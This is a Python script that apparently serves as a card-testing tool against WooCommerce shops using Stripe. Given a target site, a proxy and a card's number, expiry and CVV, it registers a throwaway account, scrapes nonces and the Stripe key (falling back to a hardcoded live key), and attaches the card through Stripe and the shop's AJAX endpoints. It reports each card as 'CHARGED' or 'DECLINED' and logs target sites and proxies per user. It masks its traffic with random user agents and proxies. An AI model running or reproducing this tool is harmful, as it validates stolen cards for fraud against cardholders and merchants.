import asyncio
import re
import json
import random
import os
import sys
import uuid
import warnings
import aiohttp
from datetime import datetime
from urllib.parse import urlparse
from fake_useragent import UserAgent

warnings.filterwarnings('ignore')

# --- Core Helper Functions ---
def gets(s, start, end):
    try:
        start_index = s.index(start) + len(start)
        end_index = s.index(end, start_index)
        return s[start_index:end_index]
    except (ValueError, AttributeError):
        return None

def generate_random_email():
    import string
    username = ''.join(random.choices(string.ascii_lowercase, k=random.randint(8, 12)))
    number = random.randint(100, 9999)
    domains = ['gmail.com', 'yahoo.com', 'outlook.com', 'protonmail.com']
    return f"{username}{number}@{random.choice(domains)}"

def generate_guid():
    return str(uuid.uuid4())

def save_data(userid, site, proxy):
    if not os.path.exists("SITES"): 
        os.makedirs("SITES")
    
    # Save WooCommerce Site
    s_path = os.path.join("SITES", f"{userid}_stripe_auth_woocommerce_site.txt")
    if os.path.exists(s_path):
        with open(s_path, "r") as f:
            if site in f.read():
                pass
            else:
                with open(s_path, "a") as f_append:
                    f_append.write(f"{site}\n")
    else:
        with open(s_path, "w") as f:
            f.write(f"{site}\n")

    # Save Proxy
    if proxy:
        p_path = os.path.join("SITES", f"{userid}_proxy.txt")
        if os.path.exists(p_path):
            with open(p_path, "r") as f:
                if proxy in f.read():
                    pass
                else:
                    with open(p_path, "a") as f_append:
                        f_append.write(f"{proxy}\n")
        else:
            with open(p_path, "w") as f:
                f.write(f"{proxy}\n")

# --- 100% ORIGINAL CORE LOGIC ---
async def process_stripe_card(site_url, card_data, proxy_url=None):
    ua = UserAgent()
    
    if not site_url.startswith('http'):
        site_url = 'https://' + site_url
        
    formatted_proxy = None
    if proxy_url:
        if len(proxy_url.split(':')) == 4:
            p = proxy_url.split(':')
            formatted_proxy = f"http://{p[2]}:{p[3]}@{p[0]}:{p[1]}"
        else:
            formatted_proxy = f"http://{proxy_url}"
            
    try:
        timeout = aiohttp.ClientTimeout(total=70)
        connector = aiohttp.TCPConnector(ssl=False)
        
        async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
            parsed = urlparse(site_url)
            domain = f"{parsed.scheme}://{parsed.netloc}"
            email = generate_random_email()
            
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'user-agent': ua.random
            }
            
            # Step 1: Get Registration Page & Nonce
            async with session.get(site_url, headers=headers, proxy=formatted_proxy) as resp:
                resp_text = await resp.text()
            
            register_nonce = (gets(resp_text, 'woocommerce-register-nonce" value="', '"') or 
                             gets(resp_text, 'id="woocommerce-register-nonce" value="', '"') or 
                             gets(resp_text, 'name="woocommerce-register-nonce" value="', '"'))
                             
            # Step 2: Register Account
            if register_nonce:
                username = email.split('@')[0]
                password = f"Pass{random.randint(100000, 999999)}!"
                register_data = {
                    'email': email,
                    'wc_order_attribution_source_type': 'typein',
                    'wc_order_attribution_referrer': '(none)',
                    'wc_order_attribution_utm_campaign': '(none)',
                    'wc_order_attribution_utm_source': '(direct)',
                    'wc_order_attribution_utm_medium': '(none)',
                    'wc_order_attribution_utm_content': '(none)',
                    'wc_order_attribution_utm_id': '(none)',
                    'wc_order_attribution_utm_term': '(none)',
                    'wc_order_attribution_utm_source_platform': '(none)',
                    'wc_order_attribution_utm_creative_format': '(none)',
                    'wc_order_attribution_utm_marketing_tactic': '(none)',
                    'wc_order_attribution_session_entry': site_url,
                    'wc_order_attribution_session_start_time': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
                    'wc_order_attribution_session_pages': '1',
                    'wc_order_attribution_session_count': '1',
                    'wc_order_attribution_user_agent': headers['user-agent'],
                    'woocommerce-register-nonce': register_nonce,
                    '_wp_http_referer': '/my-account/',
                    'register': 'Register'
                }
                
                async with session.post(site_url, headers=headers, data=register_data, proxy=formatted_proxy) as reg_resp:
                    reg_text = await reg_resp.text()
                
                if 'customer-logout' not in reg_text and 'dashboard' not in reg_text.lower():
                    async with session.get(site_url, headers=headers, proxy=formatted_proxy) as login_resp:
                        login_resp_text = await login_resp.text()
                    login_nonce = gets(login_resp_text, 'woocommerce-login-nonce" value="', '"')
                    if login_nonce:
                        login_data = {
                            'username': username,
                            'password': password,
                            'woocommerce-login-nonce': login_nonce,
                            'login': 'Log in'
                        }
                        await session.post(site_url, headers=headers, data=login_data, proxy=formatted_proxy)

            # Step 3: Navigate to Add Payment Method
            add_payment_url = site_url.rstrip('/') + '/add-payment-method/'
            if '/my-account/add-payment-method' not in add_payment_url:
                add_payment_url = f"{domain}/my-account/add-payment-method/"
                
            async with session.get(add_payment_url, headers={'user-agent': ua.random}, proxy=formatted_proxy) as add_resp:
                payment_page_text = await add_resp.text()
            
            # Step 4: Extract Nonces & Stripe Key
            add_card_nonce = (gets(payment_page_text, 'createAndConfirmSetupIntentNonce":"', '"') or 
                             gets(payment_page_text, 'add_card_nonce":"', '"') or 
                             gets(payment_page_text, 'name="add_payment_method_nonce" value="', '"') or 
                             gets(payment_page_text, 'wc_stripe_add_payment_method_nonce":"', '"'))
                             
            stripe_key = (gets(payment_page_text, '"key":"pk_', '"') or 
                         gets(payment_page_text, 'data-key="pk_', '"') or 
                         gets(payment_page_text, 'stripe_key":"pk_', '"') or 
                         gets(payment_page_text, 'publishable_key":"pk_', '"'))
                         
            if not stripe_key:
                pk_match = re.search(r'pk_live_[a-zA-Z0-9]{24,}', payment_page_text)
                if pk_match:
                    stripe_key = pk_match.group(0)
            
            if not stripe_key:
                stripe_key = 'pk_live_VkUTgutos6iSUgA9ju6LyT7f00xxE5JjCv'
            elif not stripe_key.startswith('pk_'):
                stripe_key = 'pk_' + stripe_key

            # Step 5: Vault Card with Stripe
            stripe_headers = {
                'accept': 'application/json',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'user-agent': ua.random
            }
            stripe_data = {
                'type': 'card',
                'card[number]': card_data['number'],
                'card[cvc]': card_data['cvc'],
                'card[exp_month]': card_data['exp_month'],
                'card[exp_year]': card_data['exp_year'],
                'allow_redisplay': 'unspecified',
                'billing_details[address][country]': 'AU',
                'payment_user_agent': 'stripe.js/5e27053bf5; stripe-js-v3/5e27053bf5; payment-element; deferred-intent',
                'referrer': domain,
                'client_attribution_metadata[client_session_id]': generate_guid(),
                'client_attribution_metadata[merchant_integration_source]': 'elements',
                'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
                'client_attribution_metadata[merchant_integration_version]': '2021',
                'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
                'client_attribution_metadata[payment_method_selection_flow]': 'merchant_specified',
                'client_attribution_metadata[elements_session_config_id]': generate_guid(),
                'client_attribution_metadata[merchant_integration_additional_elements][0]': 'payment',
                'guid': generate_guid(),
                'muid': generate_guid(),
                'sid': generate_guid(),
                'key': stripe_key,
                '_stripe_version': '2024-06-20'
            }
            
            async with session.post('https://api.stripe.com/v1/payment_methods', headers=stripe_headers, data=stripe_data, proxy=formatted_proxy) as pm_resp:
                pm_json = await pm_resp.json()
            
            if 'error' in pm_json:
                return False, pm_json['error']['message']
                
            pm_id = pm_json.get('id')
            if not pm_id: return False, 'Failed to create Payment Method'

            # Step 6: Confirm with WooCommerce AJAX endpoints
            confirm_headers = {
                'accept': 'application/json, text/javascript, */*; q=0.01',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': domain,
                'x-requested-with': 'XMLHttpRequest',
                'user-agent': ua.random
            }
            
            endpoints = [
                {'url': f"{domain}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent", 'data': {'wc-stripe-payment-method': pm_id}},
                {'url': f"{domain}/wp-admin/admin-ajax.php", 'data': {'action': 'wc_stripe_create_and_confirm_setup_intent', 'wc-stripe-payment-method': pm_id}},
                {'url': f"{domain}/?wc-ajax=add_payment_method", 'data': {'wc-stripe-payment-method': pm_id, 'payment_method': 'stripe'}}
            ]
            
            for endp in endpoints:
                if not add_card_nonce: continue
                if 'add_payment_method' in endp['url']:
                    endp['data']['woocommerce-add-payment-method-nonce'] = add_card_nonce
                else:
                    endp['data']['_ajax_nonce'] = add_card_nonce
                    
                endp['data']['wc-stripe-payment-type'] = 'card'
                
                try:
                    async with session.post(endp['url'], data=endp['data'], headers=confirm_headers, proxy=formatted_proxy) as res:
                        text = await res.text()
                        if 'success' in text:
                            js = json.loads(text)
                            if js.get('success'):
                                status = js.get('data', {}).get('status')
                                return True, f"Approved (Status: {status})"
                            else:
                                error_msg = js.get('data', {}).get('error', {}).get('message', 'Declined')
                                return False, error_msg
                except:
                    continue
                    
            return False, 'Confirmation failed on site endpoints'
            
    except Exception as e:
        return False, f'System Error: {str(e)}'

async def check_card(site, cc, mes, ano, cvv, proxy=None):
    card_data = {'number': cc, 'exp_month': mes, 'exp_year': ano, 'cvc': cvv}
    is_approved, response_msg = await process_stripe_card(site, card_data, proxy_url=proxy)
    
    response_lower = response_msg.lower()
    
    if 'requires_action' in response_lower or 'succeeded' in response_lower:
        status = 'CHARGED'
    elif is_approved:
        status = 'CHARGED'
    else:
        status = 'DECLINED'
    
    return {
        'status': status,
        'msg': response_msg
    }

async def main():
    if len(sys.argv) < 4:
        print(json.dumps({"status": "ERROR", "msg": "Missing Args. Format: USERID SITE CC [PROXY]"}))
        return

    uid = sys.argv[1]
    site = sys.argv[2]
    cc_input = sys.argv[3]
    proxy_input = sys.argv[4] if len(sys.argv) > 4 else None

    # Save data to SITES folder
    save_data(uid, site, proxy_input)

    try:
        parts = cc_input.split('|')
        cc, mes, ano, cvv = parts
        ano_full = ano if len(ano) == 4 else f"20{ano}"
        
        result = await check_card(site, cc, mes, ano_full, cvv, proxy_input)
        print(json.dumps(result))
        
    except Exception as e:
        print(json.dumps({"status": "ERROR", "msg": str(e)}))

if __name__ == "__main__":
    asyncio.run(main())
